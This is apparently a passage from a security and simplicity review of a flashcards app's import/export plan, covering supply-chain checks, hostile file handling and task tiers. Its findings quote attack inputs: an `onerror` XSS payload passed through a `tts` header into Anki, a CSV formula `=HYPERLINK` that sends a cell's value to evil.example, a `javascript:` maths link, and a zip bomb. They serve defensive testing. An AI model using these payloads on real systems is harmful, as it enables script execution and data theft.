- **Permissions: fine, with findings.** No new package has an install script (verified: all nine
  lockfile additions; `saxen`'s `prepare` runs only on git installs), and `npm ci` runs with scripts
  off. Import writes to the device only on the learner's click, and Replace asks first. Gaps: three
  tasks that store data or add runtime code are at Tier 2 (F3); `make anki-check`'s Python runs with
  the user's full rights (F5).
- **Network exposure: fine.** The `src/convert` browser bundle has no `fetch`, XHR, WebSocket,
  `sendBeacon`, `importScripts`, `eval` or `new Function` (verified, grep of the built chunk). It
  holds `read-excel-file`, `write-excel-file`, `fflate`, `turndown`'s browser build and `marked`.
  `turndown` parses with `DOMParser`, an inert document where nothing loads or runs. `domino`,
  `unzipper-esm`, `graceful-fs`, `worker-f`, `node-int64` and the `saxen` package (read-excel-file
  vendors its own copy) are Node-only and not bundled. fflate's workers start from `blob:` URLs the
  bundle makes; under CSP3 they inherit the page's policy, so Task 9's ruling holds. `make add`'s
  requests go only to the npm registry, through npm.
- **Failing closed: fine, with findings.** Verified: `make add` puts both package files back on an
  `ETARGET` (DOMPurify 3.5.1), a `file:` tarball and a linked folder. A non-workbook, non-UTF-8 text
  or unclosed quote is refused with a message. XML entity tricks don't expand. Gaps: an interrupted
  `make add` leaves unchecked files (F8), `studyHere` can write part of an import and show nothing
  (F6), and Import has no size bound (F7).
- **Injection: fine, with findings.** The preview is React text. Imported values reach the screen only
  through the sanitiser, and `resolveUrl` drops the `javascript:` link `turndown` writes from an Anki
  `<a>`. Twenty hostile inputs to `markdownToHtml` gave no tag or attribute but its own and no
  non-https target (verified). `.xlsx` export writes shared strings only, with 0 formulas in
  LibreOffice (verified). Gaps: a deck's `tts` setting reaches Anki as raw HTML (F1), and the
  CSV/TSV formula warning misses header and tag cells (F2).
- **Logging: fine.** Phase 3's listings have no `console` call but `build/supply-check.ts`, which
  prints names, versions, dates and addresses. `read-excel-file` logs step timings only behind a
  `window.READ_EXCEL_FILE_CHECKPOINTS` flag. `marked` logs only with `silent`, which isn't set.

### The supply chain

**Task 0's check in `make add`** (verified in scratch; the run listed exactly the plan's 7 packages):
- **Transitive packages: yes.** Every new name@version in the lockfile is listed, nested and scoped
  ones included. It misses a changed `resolved` or `integrity` on a name@version already there, and
  a dev-only package becoming a runtime one: `graceful-fs` 4.2.12 lost `dev: true` through
  `unzipper-esm`, unlisted (F8).
- **Hosts: yes.** A `file:` tarball and a linked folder were refused.
- **Integrity: present or not only.** All of this phase's packages are sha512, and `npm ci` checks
  the hashes.
- **Publish age: yes,** from the registry's own times. `--before` keeps ranges back, and an exact pin
  that is too young stops npm. It holds only inside `make add`: Dependabot (7 days) and CI bypass it
  (F4).
- **A refusal restores the package files: yes, but not on an interrupt** (F8).
- **Install scripts:** not reported by the check (F8). None of the new packages has one.

**The new runtime dependencies** (the baseline for Tasks 1 and 4's Tier 1 audit):

| Package | Pin | On disk | Shipped to the browser | Install script | eval / network |
|---|---|---|---|---|---|
| `read-excel-file` | 9.3.17 exact | 3.2 MB | yes, the `universal` entry | none | none |
| `write-excel-file` | 4.1.1 exact | 2.7 MB | yes | none | none |
| `fflate` | 0.8.3, by caret | 0.8 MB | yes; blob workers | none | none |
| `turndown` | 7.2.5 exact | 0.2 MB | yes, the browser build | none | none |
| `@mixmark-io/domino` | 2.2.0, by caret | 8.6 MB | no (Node only) | none | — |
| `saxen`, `unzipper-esm`, `worker-f`, `node-int64` | by caret | 1.4 MB | no | none | — |

- All of them come from `registry.npmjs.org`, are MIT, and have no provenance attestation.
- `read-excel-file` and `write-excel-file` have one maintainer between them. `read-excel-file` put out
  14 versions in the last 90 days, the newest on 2026-12-06 (F4).
- The bundled `src/convert` chunk is 363 KB unminified (88 KB gzip), and loaded lazily (Y4).
- `npm audit --omit=dev` finds 0 advisories once DOMPurify is 3.5.0.

**The DOMPurify upgrade after Task 0:**
- DOMPurify 3.5.0 was published 2026-11-22T14:32Z, so it passed the check at 2026-12-07T05:15Z
  (verified). 3.5.1 (2026-12-02) is refused until 2026-12-16.
- Its tag and attribute allowlists are unchanged from 3.4.18. The sanitiser's removal code changed
  in about 217 lines.
- `src/render`'s 154 tests pass with 3.5.0 (verified). The Chromium probes were not run.
- It is a forward note, not a task: it has no steps, review or close (F3).

### A hostile spreadsheet, CSV or Anki text

- **XML entity expansion and XXE: safe** (verified). `read-excel-file`'s vendored saxen leaves
  `&g;` (a billion-laughs chain) and `&ext;` (a `SYSTEM` entity) undecoded, and reads no file. Only
  numeric references decode.
- **Zip bomb: no bound** (verified, F7). A 207 KB `.xlsx` whose sheet inflates to 210 MB took 53 s,
  then failed with "Maximum call stack size exceeded". Every `.xml` entry is inflated with no size
  check.
- **Formula cells in an `.xlsx`:** read as their cached value, never as the formula (verified).
- **HTML in cells:** it stays text in the preview and goes through the sanitiser when studied.
  - Anki `#html:true` fields become Markdown. `<img onerror>` becomes `![](x)`, and an
    `<a href="javascript:…">` becomes a Markdown link that `resolveUrl` drops.
  - `<svg><script>` and `<iframe>` come out empty.
  - Encoded maths becomes `$<img …>$`. That is still only a deck value, which KaTeX draws with
    `trust: false`.
  - A hostile file can't put anything in a deck that a hostile deck file couldn't already.
- **`local:` id spoofing:**
  - An imported deck's id is `local:` plus `fileBase(name)` and `.txt` or `.md`: only letters,
    digits and `-`. It can't take a repo id's shape or a folder.
  - A clash with a deck already on the device waits for Replace (R21).
  - Two decks in one import whose names give the same file name are not checked, and the second
    overwrites the first (F6).

### Is every exported file safe to open in a spreadsheet?

- **`.xlsx`: yes** (verified). Every cell is a shared string, so a value starting with `=` stays
  text. C0 controls, U+FFFE and lone surrogates are dropped, and the file still opens. LibreOffice
  found 0 formulas. Excel and Numbers were not checked.
- **CSV and TSV: no, by design** (council S14: values are kept as they are, with a warning). The
  warning misses cells. LibreOffice's default CSV import turned 4 cells of the app's export into
  formulas while `formulaWarnings` returned none (F2).
- **Table `.txt`, `.md` and `.anki.txt`:** these aren't spreadsheet files. They hold the same values
  with no warning (F2's hint text).

### Tiers against AGENTS.md:25-27

| Task | Plan | Should be | Why |
|---|---|---|---|
| 0 | 1 | 1 | the guard on every package |
| DOMPurify upgrade | no task | 1 | the sanitiser's library (F3) |
| 1 | 2 | **1** | adds `read-excel-file` and `write-excel-file`: "any new runtime dependency" |
| 2, 3, 6 | 2 | 2 | pure; they store nothing |
| 4 | 2 | **1** | adds `turndown` |
| 5 | 2 | 2 | stays 2, but its review must check S15 field by field (F1) |
| 7 | 2 | **1** | `studyHere` stores decks and, with Replace, replaces one that has progress. The plan's reason for Tier 2 (plan:2750, "changes nothing in `src/github`") was about the save, which is now Phase 7's |
| 8 | 2 | 2 | reads and downloads only |
| 9 | 1 | 1 | the CSP. The ruling is sound: blob workers inherit the policy, and `script-src` is unchanged |
| 10 | 3 | 3 | |

### Findings (most important first)

**F1. Anki-text export passes a deck's `tts` setting into a field as raw HTML. Important (verified
with Anki's own import).**
- **Where:**
  - plan:1568-1570, `ttsToAnki`: it escapes the text but writes `lang` raw;
  - plan:2265-2267, `ankiField`;
  - `src/format/table.ts:216` and `blocks.ts:169`: the `tts` setting is read with no check;
  - plan:65, the Global Constraint "Anki-text export escapes any raw HTML in a side".
- **Attack:**
  - A deck from a public repo sets `#tts:zh]<img src=x onerror=…>[x`. The learner exports it as
    Anki text and imports it into Anki.
  - Anki 26.9.4's `import_csv` stored the Back field as
    `[anki:tts lang=zh]<img src=x onerror=alert(document.title)>[x]你好[/anki:tts]`. Anki renders
    fields as HTML in its webview.
  - Related, not verified: `$\href{javascript:…}{x}$` passes through to Anki's MathJax unchanged. S15's
    link rule doesn't reach maths.
- **Fix:**
  - `ttsToAnki` writes the speech tag only when `lang` is a BCP 47 tag
    (`/^[A-Za-z]{2,3}(-[A-Za-z0-9]{1,8})*$/`). Otherwise the value goes through `markdownToHtml`.
  - Add a test in `html.test.ts` and in `anki-text.test.ts` with a hostile `#tts`.
  - Drop `\href`, `\url`, `\class`, `\style`, `\cssId` and `\data…` from exported maths, or record in
    the spec that maths passes to Anki as written.
  - Separately, at Tier 2: `validateDeck` flags a `tts` value that isn't a language tag.

**F2. The CSV and TSV formula warning misses header-line cells and tags. Important (verified in
LibreOffice).**
- **Where:**
  - plan:3932-3937, `formulaWarnings`: it reads `card.values` only, and tags live in `card.tags`;
  - plan:3973, plan:3978.
- **Attack:**
  - A deck named `Vocab,=1+1`, with a side named `=SUM(1+1)` (Phase 1's side-name rule allows a
    leading `=`) and a tag `=HYPERLINK("https://evil.example/?"&A9)`.
  - In CSV, the header lines split at commas. `#deck:`, `#columns:` and `#key:` each put cells of
    their own in the sheet.
  - LibreOffice's default CSV import made 4 formula cells; `formulaWarnings` returned `[]`.
  - The TSV, with "Evaluate formulas", made 2.
  - S14's warning is the only defence, and here it says nothing.
- **Fix:**
  - Warn from the written text: split it (without the byte-order mark) with `src/format`'s
    `readRows`, and test every cell, header lines included.
  - Test it with this deck.
  - The table `.txt` and Anki-text hints say these files aren't for spreadsheets.

**F3. Three tasks sit below the extended Tier 1 line, and the plan quotes the old line as verbatim.
Important (process).**
- **Where:**
  - plan:66, the Global Constraint, which lacks "stores, merges or deletes a learner's data" and
    "any new runtime dependency";
  - plan:529 (Task 1), plan:1333 (Task 4), plan:2713 and plan:2750 (Task 7);
  - plan:525, the DOMPurify upgrade: a note with no steps, review or close.
- **Failure:** this is F6's failure mode from the Phase 2 end council, repeating. Two new libraries
  that ship to every learner, and the store writes, would get no security checklist.
- **Fix:**
  - Requote AGENTS.md's line.
  - Put Tasks 1, 4 and 7 at Tier 1, with the security checklist. For 1 and 4, add the package audit
    (install scripts, network, eval, storage, the lockfile diff), with the table above as its
    baseline.
  - Make the DOMPurify upgrade Task 0a at Tier 1: `make add PKGS="dompurify@3.5.0"`, the sanitiser
    tests, the Chromium probes, and its own close.

**F4. The 14-day rule holds only inside `make add`: Dependabot and CI bypass it. Important.**
- **Where:**
  - `.github/dependabot.yml:26` (npm cooldown 7 days);
  - `.github/workflows/ci.yml` (no lockfile check);
  - plan:436-446.
- **Failure:**
  - Dependabot's Friday PRs rewrite `package-lock.json`, taking a direct version 7 days old and its
    caret-range dependencies at any age.
  - `read-excel-file` shipped 14 versions in 90 days (newest 2026-12-06) from one maintainer, with
    no provenance. So the rule will apply to it once, at its add.
- **Fix:**
  - A CI step on any PR that touches `package-lock.json`, Dependabot's included: run
    `node build/supply-check.ts` with the merge base's lockfile and the PR's.
  - Raise Dependabot's npm cooldown to 14 days.
  - Both tighten a guard.

**F5. `make anki-check` runs the `anki` wheel's 13 transitive packages at their newest, unhashed,
with Dan's secrets in the environment. Important (verified).**
- **Where:** plan:2295-2298 (the PEP 723 block), plan:2363-2366 (the target).
- **Failure:**
  - Today it resolves `markdown` 3.11.4, `charset-normalizer` 3.5.3 and `idna` 3.21, each under 14
    days old. With `exclude-newer = "2026-11-22T00:00:00Z"` it picks 3.11.3, 3.5.2 and 3.20.
  - They run with the user's rights in a shell that exports secrets. That is the threat the
    Makefile's S8 comment names, here outside `make add`.
- **Fix:**
  - In the script block: `[tool.uv]` with `exclude-newer` (uv 0.13 honours it; verified).
  - `uv lock --script scripts/anki_check.py`, so the hashes are committed.
  - The recipe runs `env -i PATH="$PATH" HOME="$HOME" uv run …`.
  - Name it in Task 0's guard list.

**F6. `studyHere` doesn't refuse two decks with one path, and isn't atomic. Important (Tier 1
learner data; part verified).**
- **Where:**
  - plan:3170-3193 (`studyHere`);
  - plan:3354-3359 (`study()`, with no `catch`);
  - compare plan:3225, where `importChanges` refuses two decks on one path.
- **Failure:**
  - Verified: an Anki text with decks `Chinese::HSK 1` and `chinese hsk 1` gives both the path
    `chinese-hsk-1.txt`.
  - By reading: both are put under `local:chinese-hsk-1.txt`, the second replacing the first. The
    page then says both are on this device.
  - A storage refusal partway through keeps part of the import, and shows nothing.
- **Fix:**
  - Before keeping anything, refuse duplicate paths, or number them as `exportNames` does.
  - Write the decks in one transaction.
  - Catch the error in `study()` and show the browser's words, as the grade path does.
  - Add a test for each.

**F7. Import has no size bound: a zip bomb freezes the page. Minor (verified in Node).**
- **Where:**
  - plan:1254, plan:2603 (`file.arrayBuffer()` on any size);
  - `read-excel-file`'s unzip, which filters entries by name only;
  - plan:790 and plan:2169 (`Math.max(...rows)`).
- **Failure:**
  - A 207 KB `.xlsx` (a 210 MB sheet) took 53 s, then failed with "Maximum call stack size
    exceeded".
  - In the browser, the XML parse runs on the main thread.
  - A spread over about 100,000 or more rows throws the same error.
  - The learner picks the file, and it fails closed.
- **Fix:**
  - Refuse a file over a set size before reading it, as Phase 2's imports do.
  - Read the zip's declared sizes with fflate's `unzip` filter, and refuse a sheet or
    `sharedStrings.xml` over a cap.
  - Cap the rows.
  - Use a loop instead of the spreads.

**F8. Task 0's recipe and check: five gaps. Minor (b, c and e verified; a by reading).**
- **Where:** plan:436-446 (the recipe), plan:348-357 (`newPackages`), plan:360-378 (`judge`).
- **The gaps:**
  - **(a)** There is no `trap`. A kill between npm's lockfile write and the check's end leaves both
    files changed and unchecked. The next `make test` installs them through `npm ci`.
  - **(b)** Two `make add` calls in one second leave the second package uninstalled. `node_modules`
    and `package-lock.json` share an mtime, so make skips `npm ci`. Task 4's two adds did this:
    `@types/turndown` was in `package.json`, not installed, and `tsc` failed.
  - **(c)** The check keys on name@version only. A changed `resolved` or `integrity` on an existing
    entry passes unlisted, and so does a dev-only package becoming a runtime one (`graceful-fs`).
  - **(d)** `hasInstallScript` is never printed.
  - **(e)** A link target prints with no name (`REFUSED  @1.0.0`).
- **Fix:**
  - Run npm on copies in the temp folder, and copy them in only on a pass (or restore on
    EXIT/INT/TERM).
  - On a pass, run `npm ci` directly, not through the timestamp rule.
  - Key on name, version, `resolved` and `integrity`, and list dev-to-runtime moves.
  - Print install-script flags.
  - Name the lockfile path when an entry has no name.


## Simplicity

## Phase 3 start council: simplicity

Read-only review of `docs/superpowers/plans/2026-11-30-flashcards-phase-3.md` at `phase-3` 87858a5. I
read it against the code as merged (`src/`), the spec, AGENTS.md, the Phase 2 end council's simplicity
findings and the Phase 2 retro. Two claims were checked in a scratch clone with its own `node_modules`:
the plan's listings applied and built, and the chunks measured (finding 15). The repo was not touched,
and nothing is left running. No finding drops one of Dan's decisions. Where one changes an interface
or a ruling, that interface or ruling is an agent's or a council's (R21, Y4, Y6, S14), and it says so.

Severity: **Important** means do it at this start, before Task 0 or 1 builds. **Minor** means fix it
when the task it touches is written or built.

### Answers to the brief

1. **More than the spec and Dan's decisions need:**
   - the save half of Task 7 (finding 1);
   - `readSpreadsheet` as a second dispatcher (5);
   - three error classes (7);
   - `ExportOption.Settings` with no Phase 3 user (8);
   - the `'strip'` mode (9);
   - the supply check's second age rule (11);
   - Task 10 (12);
   - barrel names nobody imports (14).

   Duplicated converters and helpers: the Anki header parser (6), and the Library's slug, local-deck
   literal and rule sentence, plus the formula regex (10).
2. **Consolidate first:** the architecture doc (3). The progress wording and the store readers can wait
   for Phase 7, because Phase 3 touches neither. The two pieces of them that Phase 3 does reach are
   the text Blob copies and a plural helper (4).
3. **Task size:** Tasks 5 and 7 are each several things. The extended Tier 1 line would make Tasks 1,
   4 and 7 Tier 1 for one line each (2, 13).
4. **Length:** 4,422 lines. About 1,100 could go with no code listing lost (1, 13).
5. **The bundle:** yes, the new libraries load only when the page opens. The service worker still
   downloads them at install, and the plan doesn't say so (15).

### Findings

#### 1. Task 7's save half is still listed, and the listing doesn't build. Important.
- **Where:**
  - the save code: plan:3080-3282 (`importActions.ts`: `SaveFormat`, `SAVE_FORMATS`, `IMPORT_CHUNK`,
    `IMPORT_PAUSE_MS`, `SaveTarget`, `SaveOptions`, `SaveOutcome`, `SaveError`, `deckFilePath`,
    `deckText`, `importChanges`, `commitMessage`, `saveToRepo`);
  - the save UI in `ImportPanel` (plan:3304-3551): nine `useState`s, the form, "Save to a repo";
  - the tests: seven unit tests (plan:2893-2981) and three e2e tests (plan:3023-3028, :3043-3073);
  - the stale text: the header's `commitFiles` sentence (plan:7), *Global Constraints*' `fakeToken`
    line and import commit message line (plan:64, :85), and *Review Focus* 4's repo half
    (plan:100-103).
- **Checked:**
  - with the plan's files applied in a scratch clone, `vite build` stops with four `MISSING_EXPORT`
    errors: `canWrite`, `signedIn`, `commitFiles` and `ConflictError` are not exported by
    `src/github/index.ts`;
  - the Phase 2 start note (plan:17-30) and the Phase 2 end note (plan:55-56, :2741-2743) both leave
    this cut to this council.
- **Simpler:**
  - cut it now;
  - carry the design to Phase 7's Task 11 as requirements, not code: chunks of 40 a minute apart
    (R17), replacing only the sha that was shown (R21), media before decks, and never `APP_REPO`.
    Phase 7 writes its listing against its own `commitWithLogs` (Y9: "one read, merge, commit and
    retry helper, the editor's too"), so this `saveToRepo`'s commit loop would be a second one;
  - Phase 7's save formats should be `EXPORT_OPTIONS`' builders, not a second list: `SAVE_FORMATS`
    repeats four of its labels;
  - drop the forward claims that Phase 4 consumes `saveToRepo`, `importChanges` or `SaveOutcome`
    (plan:3643 and :4411; Phase 4 has no mention), and that Phase 5 reuses `saveToRepo` (Phase 5 has
    no mention).
- **Saves:** about 400 plan lines, 250 lines of code and 10 tests. Task 7 drops from 967 lines to
  about 450. The page loses a button that could only answer "sign in first" until Phase 7.
- **Risks:** Phase 7's Task 11 outline must keep R17 and R21; it already names S32's save half.

#### 2. The extended Tier 1 line makes three large tasks Tier 1 for one line each. Important.
- **Where:**
  - AGENTS.md:25-27 now names "any new runtime dependency" and "any change that stores, merges or
    deletes a learner's data on the device". The plan still quotes the old line (plan:66);
  - Tasks 1 and 4 each open with a runtime `make add` (plan:560, :1359);
  - Task 7's `studyHere` stores device decks, and replaces one that "may hold progress" (plan:3168-3194);
  - the DOMPurify upgrade (plan:525) is a note between Tasks 0 and 1, with no task number, no **Now**
    entry and no close, so nothing makes it happen.
- **Simpler:**
  - **Task 0b, "The phase's dependencies":** Tier 1. It holds the three `make add`s and the DOMPurify
    upgrade, with one security checklist over the lockfile diff. Task 0's scratch run already did
    those adds. Tasks 1 and 4 then use installed libraries and stay Tier 2;
  - **Split Task 7:** 7a is `studyHere` and `localDeck` with their five tests, at Tier 1, about 80
    lines. 7b is the page and its e2e test, at Tier 2;
  - update the quoted Tier 1 line.
- **Saves:** two Tier 1 checklists run over 400-line feature diffs. The Tier 1 one runs on the
  lines that carry the risk instead. DOMPurify gets a home.
- **Risks:** for a few tasks the libraries sit unused in `package.json`. Nothing checks for that.

#### 3. Trim `docs/architecture.md` before Phase 3 adds to it. Important.
- **Where:**
  - the doc is now 89.6 KB (81 KB at the end council's count). *Module interfaces* (`docs/architecture.md:126`
    to the end) is about 78 KB of that, and 43 of its lines are over 300 characters;
  - the retro says "Trim it at Phase 3's start" (phase-2-retro:88-89), and the end council's
    simplicity 11 says the same. No Phase 3 task does it;
  - Tasks 4, 5, 6 and 7 each add signatures with trailing comments (plan:1581-1587, :2416-2425,
    :2642-2647, :3602-3606), and so does phase end step 4. That is the pattern simplicity 11 named.
    Task 5's lines change again when the finding 9 change drops a parameter.
- **Simpler:**
  - a Tier 3 task before Task 1 (or the start's own commit) cuts the interfaces to signatures with one
    clause each, and the diagram labels to names;
  - each Phase 3 doc step then adds one line per new export;
  - the plan's "as in `docs/architecture.md`" pointers (plan:1121, :1123) go, since the listing gives
    the code.
- **Saves:** the per-task doc tax in this phase and Phases 4–7, and the drift it invites. Of the
  three consolidations the end council named, this is the only one Phase 3 builds on.
- **Risks:** later plans quote the page. One pass of Phase 3's forward look rewrites the quotes.

#### 4. The other two named consolidations can wait for Phase 7, except two pieces. Minor.
- **Progress wording** (end council simplicity 4) and **the meta readers** (7):
  - Phase 3 changes nothing in `src/progress`, `src/ui/progress` or the `meta` store, and adds no key;
  - Phase 7 adds `publicLogs` and rewrites the progress states, so do both at Phase 7's start;
  - doing them now would add Tier 1 store work to a phase that needs none.
- **The text Blob copies:**
  - Task 8 adds `textBlob`, but leaves the three hand-built TSV Blobs (`DeckProgress.tsx:85`,
    `OrphanedProgress.tsx:32`, `SettingsPage.tsx:50`) on a phase-end row;
  - the scratch build's main chunk holds `charset=utf-8` four times;
  - switch the three in Task 8's own commit, as three one-line edits.
- **Plurals:**
  - Phase 3 adds more hand-written plurals, and two are wrong for 1: the preview's
    `{deck.cards.length} cards` (plan:3428) says "1 cards", and `saved()` (plan:3320, which goes
    with finding 1) says "1 files";
  - the Library already says "1 cards" (`LibraryPage.tsx:130`);
  - one `count(n, noun)` beside `words.ts`' `reviews`, or in a `src/ui/words.ts`, fixes all three.
- **Saves:** three Blob copies, and a wording bug before it ships.
- **Risks:** none in behaviour.

#### 5. `readSpreadsheet` is a second import dispatcher. Minor.
- **Where:**
  - `spreadsheet.ts` (plan:1233-1262) switches on `.xlsx`, `.csv` and `.tsv`, with its own extension
    regex (plan:1238) and its own refusal ("isn't a spreadsheet");
  - `readImport` (plan:2569-2625) switches on the same extensions with a second regex, a second
    refusal, and calls it;
  - Phase 1 already has `extensionOf`, `formatOf` and `DECK_EXTENSIONS` (`src/format/deck.ts:11-21`);
  - `readSpreadsheet` has one app caller, and Phases 4–7 never name it.
- **Simpler:**
  - `readImport`: `.xlsx` → `readXlsx`; `formatOf(name)` → `decodeUtf8`, then the Anki check, then
    `parseDeck`; anything else is refused;
  - `IMPORT_EXTENSIONS = [...Object.keys(DECK_EXTENSIONS), '.xlsx']`;
  - `decodeUtf8` moves into `import.ts`;
  - Task 3 becomes "CSV and TSV out", and its read tests go through `readImport` or `parseDeck`.
- **Saves:** a module, a dispatcher, two regexes, a refusal and its test.
- **Risks:** the architecture doc's `readSpreadsheet` line goes. It is an agent's interface, not
  Dan's.

#### 6. Anki text re-parses headers Phase 1 already reads. Minor.
- **Where:**
  - `readHeader` (plan:2074-2106) handles `separator`, `html`, `columns`, `deck`, `tags column`,
    `key`, `tts` and `directions`. Those are Phase 1's `KNOWN_HEADERS` (`src/format/table.ts:19`);
  - it has a second separator-name map (`SEPARATORS`, plan:2047), beside `SEPARATOR_NAMES` and
    `separatorFromHeader` (`src/format/settings.ts:86-101`);
  - `fallbackDeck` (plan:2171) re-implements `nameFromFile`;
  - `readXlsx` (plan:818-832) and `readAnkiText` (plan:2238-2244) each tab-join the side names, set
    `separator: 'Tab'`, remap `lines.cards` to file lines and call `checkRead`.
- **Simpler:**
  - `readHeader` keeps only Anki's own keys (`notetype`, `tags`, and the `guid`, `notetype` and
    `deck` columns), and takes the separator through `separatorFromHeader`, exported from the barrel;
  - use `nameFromFile`;
  - one `src/format` helper, say `checkRows(headerLines, sides, rows, rowLines, fileName)`, serves both
    readers.
- **Saves:** a separator map, about 15 lines, and a second place to update when a header is added.
- **Risks:** Phase 1's barrel gains two names.

#### 7. Three identical error classes, and a writer that throws where its sibling returns. Minor.
- **Where:**
  - `ConvertError` (plan:1029), `SaveError` (plan:3129) and `ExportError` (plan:3909) are each
    `extends Error { issues: Issue[] }`;
  - `writeCsv` throws (plan:1223-1228), but `convertDeck` returns a `ConvertResult`;
  - so `deckText` (plan:3201-3211) and Export's `csv()` (plan:3957-3964) exist only to catch one
    class and throw another.
- **Simpler:**
  - `writeCsv` returns a `ConvertResult` whose text starts with the mark, and `ConvertError` goes;
  - Export's `inFormat` and `csv()` become one helper that throws `ExportError`;
  - `SaveError` goes with finding 1.
- **Saves:** two classes, two try/catch wrappers and a barrel name.
- **Risks:** `writeCsv`'s documented return type changes. It is an agent's interface.

#### 8. `ExportOption.Settings` is built for Phase 4, with no Phase 3 user or test. Minor.
- **Where:**
  - `ExportSettingsProps` and `Settings?` (plan:3894-3907, :3723), and `build`'s `settings?: unknown`;
  - in `ExportPanel`, the `settings` state, its two resets and the render (plan:4028, :4036, :4073,
    :4083);
  - no Phase 3 option sets `Settings`, and no Phase 3 test renders one.
- **Simpler:** Phase 4's Task 9 adds `Settings` with the `.apkg` option that uses it. Its Consumes line
  already spells the shape (phase-4.md:3815).
- **Saves:** about 15 lines of `unknown`-typed plumbing that this phase's review would read untested.
- **Risks:** Phase 4's Task 9 listing grows by those lines, a forward note's worth.

#### 9. The `'strip'` mode is an option nobody uses. Minor.
- **Where:**
  - `AppHeaders`, `ANKI_TEXT_APP_HEADERS` and `writeAnkiText`'s second parameter (plan:2041-2045,
    :2270-2283);
  - two tests (plan:1888-1908);
  - `anki-sample.test.ts`'s second file, and `anki_check.py`'s second import (plan:1921-1944,
    :2363-2366).
- **Why it can go:** the open item is settled: Anki 26.9.4's text import skips the app's headers
  (plan:76), so the app always writes `'keep'`.
- **Simpler:**
  - always write the headers;
  - `make anki-check` imports the one file, and fails if a field holds a header, as it already does;
  - if a later Anki refuses them, that check fails, and the change is made then.
- **Saves:** a type, a constant, a parameter, two tests and a file.
- **Risks:** the fallback is no longer ready-made. The check says when it's needed.

#### 10. Helpers that duplicate Phase 1 and 2 code. Minor.
- **Where:**
  - `fileBase` (plan:1973) is the Library's private `slug` (`LibraryPage.tsx:80`), plus NFC and a
    `deck` fallback;
  - `localDeck` (plan:3153) builds the same `LoadedDeck` literal as the paste
    (`LibraryPage.tsx:216`);
  - `badName` (plan:3145) restates the paste's `isLocalName` sentence (`LibraryPage.tsx:209`), which
    the plan says it copies;
  - `formulaWarnings`' `/^\s*[=+\-@"]/` (plan:3933) is `FORMULA_START` (`src/progress/log.ts:12`,
    not exported), "the same signs" by the plan's own note.
- **Simpler:**
  - one `localDeck(path, deck, flagged, now)` and one rule sentence beside `isLocalName`;
  - the Library imports `fileBase`;
  - `FORMULA_START` is exported from `src/format/values.ts` and used by both.
- **Saves:** four copies. A later change to the rule lands once: Phase 5's device-only decks and Phase
  7's id move both touch it.
- **Risks:**
  - `LibraryPage.tsx` changes; `LibraryPage.test.tsx` pins it;
  - a variant: Import could number a taken path as Paste does (`-2`), and drop `exists` and Replace.
    That reverses R21's fix (the kickoff council's, not Dan's), and loses re-importing an edited
    sheet over its progress, so I don't recommend it.

#### 11. The supply check re-proves what `--before` already enforces. Minor (security's call).
- **Where:**
  - `judge`'s age rule and `npmPublishedAt` (plan:360-393) re-check the 14 days that `npm install
    --before` already enforces (plan:124-126);
  - each package costs one `npm view` call, and the tests need date fixtures.
- **Simpler:**
  - keep `--before`;
  - keep the lockfile-diff list (name@version) and its two refusals, another host and no integrity
    hash;
  - drop the dates and `PublishedAt`.
- **Saves:** about a third of Task 0's code and tests, and a registry call per package.
- **Risks:**
  - no independent proof that npm honoured `--before`;
  - the commit body loses each package's age. Task 1's note relies on it ("`worker-f` … 17 days").
  - this is a Tier 1 guard the end council asked for, so the security reviewer decides. It is not
    built yet, so nothing is weakened.

#### 12. Task 10 is a whole task for a check the kickoff council moved to Phase 4. Minor.
- **Where:**
  - Task 10 (plan:4334-4385) has a close commit, a ledger line, a Tier 3 review, CI, and a question
    to Dan in a vibed run;
  - Y6's decision moved "the by-eye check … into Phase 4's end" (kickoff-council:643);
  - Phase 4 already offers it after its merge, holding nothing up (phase-4.md:108, :4310).
- **Simpler:**
  - drop Task 10;
  - Phase 4's after-merge offer names the Anki-text file too, since `make anki-check DIR=` keeps it;
  - S31 goes to `verified` at Task 5's close, on `make anki-check`.
- **Saves:** a task and a mid-run question. Dan never asked for it.
- **Risks:** the text import isn't looked at by eye until Phase 4's merge.

#### 13. Task 5 does four things. Minor.
- **Where:** Task 5 (842 lines) has four modules, four test files, a Python script, a make target, an
  AGENTS.md line and two docs.
- **Simpler:**
  - **5a, read Anki text:** `types.ts`, `paths.ts`, `anki-key.ts` and `readAnkiText`;
  - **5b, write Anki text and `make anki-check`:** `writeAnkiText`, `anki_check.py`, the target and
    the AGENTS.md line. Its writer test reads back through 5a, so 5b follows 5a.
  - with finding 2's split of Task 7, every build task is one thing for a fresh reviewer;
  - Task 2 (`convertDeck`, ten lines) is small but whole, and can stay.
- **Saves:** two reviews a fresh reader can hold in mind, instead of one over about 700 lines.
- **Risks:** one more close commit.

#### 14. Plan text that restates what's decided elsewhere. Minor.
- **Where:**
  - **The close step**, about 300 lines, is repeated 11 times (Task 0's at plan:487-521, for one),
    though `docs/agents/close-task.txt` and AGENTS.md's *Each task's loop* hold it;
  - **Forward notes**, 109 blockquote lines. Several contradict each other: Task 8's "Forward (Phase 1
    end)" (plan:3689) describes `DeckSummary` and `loadDecks`, which the next two notes say "no longer
    holds", and the header's "Still the start council's" list (plan:55-56);
  - **"Listing run" lines**, 11 of them, dated 2026-11-30 against Phase 1's pre-merge build;
  - **Produces lists** restate signatures the listing gives in full right below: Task 0 has eight
    bullets, Task 7 twenty. Task 5's doc step writes them a third time.
- **Simpler:**
  - one "Closing a task" section; each task keeps only its tier, scenarios, forward reads and spec
    status line;
  - apply the forward notes, then delete them. Their history is in commit bodies, as the end council's
    simplicity 12 says;
  - Produces names only what a later task or phase consumes;
  - the start's listing run replaces the "Listing run" lines.

  No code listing goes, so the writing-plans override ("full code in every step") is kept.
- **Saves:** about 700 lines, or about 1,100 with finding 1: a quarter of the plan.
- **Risks:** a subagent dispatched with one task must also get the shared close section. The
  dispatch carries it.

#### 15. The bundle: the libraries load only when the page opens, but the service worker downloads them at install. Minor (wording).
- **Checked:** a scratch clone with its own `node_modules`, the three libraries added at their pins,
  the plan's `src/convert` and `src/ui/import-export` files applied, and the four Phase 7 names stubbed
  so it builds:
  - **The lazy chunk:** `read-excel-file`, `write-excel-file`, `fflate`, `saxen`, `turndown` and all
    of `src/convert` and the panels land in `ImportExportPanels-*.js`, at 153.70 kB (45.33 kB gzip).
    It loads only when the page opens. `turndown`'s `browser` field keeps `@mixmark-io/domino` out.
  - **The main chunk:** 856.82 kB grows to 861.18 kB (+4.4 kB, 0.5%), with no Phase 3 library or
    `src/convert` string found in it. One `fflate` 0.8.3 is deduped.
  - **The precache:** 28 entries and 1,326.55 KiB grow to 29 entries and 1,480.92 KiB. The service
